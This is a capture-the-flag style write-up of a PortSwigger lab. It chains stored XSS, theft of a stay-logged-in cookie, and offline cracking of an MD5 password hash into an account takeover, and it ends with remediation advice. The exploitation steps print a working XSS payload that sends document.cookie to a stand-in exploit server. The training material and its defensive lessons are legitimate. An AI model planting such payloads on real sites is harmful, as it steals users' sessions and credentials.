# Offline Password Cracking

**Lab:** PortSwigger Web Security Academy — Authentication — Other Mechanisms
**Difficulty:** Practitioner
**Category:** Authentication / Weak Persistent Login Cookie + Stored XSS

---

## Problem

As in the previous lab, the application's "Stay logged in" cookie is built from the
username and an MD5 hash of the password, with no server-side secret:

```
stay-logged-in = base64( username + ":" + md5(password) )
```

This time, instead of brute-forcing the cookie directly, the chain requires:

1. Stealing the victim's cookie via a **stored XSS** vulnerability in the blog comment
   functionality.
2. Decoding it to recover the MD5 hash of the victim's actual password.
3. Cracking that hash **offline** (in this case, simply by looking it up — a stand-in for
   tools like hashcat/John the Ripper against a wordlist or rainbow table) to recover the
   plaintext password.
4. Logging in as the victim with the recovered password and deleting their account.

This demonstrates why hashing alone (especially with a fast, unsalted algorithm like MD5)
is not sufficient to protect a password if the hash itself leaks — once an attacker has it,
cracking it offline is just a matter of compute/wordlist coverage, with no rate limiting or
lockout to stop them.

---

## Discovery / Exploitation

1. Logged in as `wiener:peter` with **Stay logged in** checked, and inspected the
   `stay-logged-in` cookie in Burp's Proxy → HTTP history. Decoding it in Burp Decoder
   confirmed the same format as the previous lab:

   ```
   wiener:<md5(peter)>
   ```

2. Checked the blog comment functionality and found it vulnerable to **stored XSS** — comment
   content is rendered without sanitization.

3. Opened the exploit server and noted its unique ID (`YOUR-EXPLOIT-SERVER-ID`).

4. Posted a comment on one of the blog posts containing a stored XSS payload that redirects
   the victim's browser to my exploit server, appending their cookies to the URL:

   ```html
   <script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
   ```

   Since the victim (simulated admin/Carlos) periodically browses blog posts and their
   comments, this payload executes in their browser session and exfiltrates their cookies
   to a server under my control — without needing any interaction from me after posting.

5. Checked the exploit server's **access log**. A `GET` request from the victim appeared,
   with their cookies — including `stay-logged-in` — appended to the request path.

6. Decoded the stolen `stay-logged-in` cookie in Burp Decoder:

   ```
   carlos:26323c16d5f4dabff3bb136f2460a943
   ```

7. The hash `26323c16d5f4dabff3bb136f2460a943` is unsalted MD5 — fast to compute and, if the
   underlying plaintext is a common/weak password, likely to already exist in public
   hash-lookup databases or precomputed rainbow tables. Searching for the hash resolved it to
   the plaintext password: `onceuponatime`.

   *(This step stands in for running the hash through hashcat/John the Ripper with a
   wordlist like `rockyou.txt` — the outcome is the same: a weak, unsalted hash is
   effectively equivalent to storing the password in a crackable form.)*

8. Logged in as `carlos:onceuponatime`, navigated to the **My account** page, and deleted
   the account — solving the lab.

---

## Proof of Concept

1. Attacker posts a stored XSS payload as a blog comment that exfiltrates
   `document.cookie` to an attacker-controlled server on page load.
2. Victim (Carlos) views the blog post; the payload fires in their authenticated session
   and their `stay-logged-in` cookie is sent to the attacker's exploit server access log.
3. Attacker Base64-decodes the cookie to recover `carlos:<md5-hash>`.
4. Attacker cracks the MD5 hash offline (lookup / wordlist attack) to recover the plaintext
   password `onceuponatime`.
5. Attacker logs in directly as `carlos` using the recovered credentials and deletes the
   account — full account takeover, chained from a stored XSS bug to a weak cookie design.

---

## Remediation

- **Fix the stored XSS** at the source: HTML-encode/sanitize all user-supplied comment
  content before rendering, and apply a strict Content-Security-Policy to limit the impact
  of any injection that slips through.
- **Never expose password hashes to the client**, even indirectly via a cookie. The
  stay-logged-in token should be an opaque, random, server-side-validated value — not a
  function of the password.
- If passwords must be hashed for storage, use a **slow, salted** algorithm designed for
  passwords (bcrypt, scrypt, or Argon2), not a fast general-purpose hash like MD5 — this
  makes offline cracking computationally expensive even if a hash does leak.
- Set the `HttpOnly` flag on session/authentication cookies so they cannot be read via
  `document.cookie` by injected JavaScript in the first place — this alone would have
  stopped this specific exfiltration technique even with the XSS bug present.
- Enforce password complexity/length and check new passwords against known-breached
  password lists to reduce the chance that even a leaked hash cracks quickly.
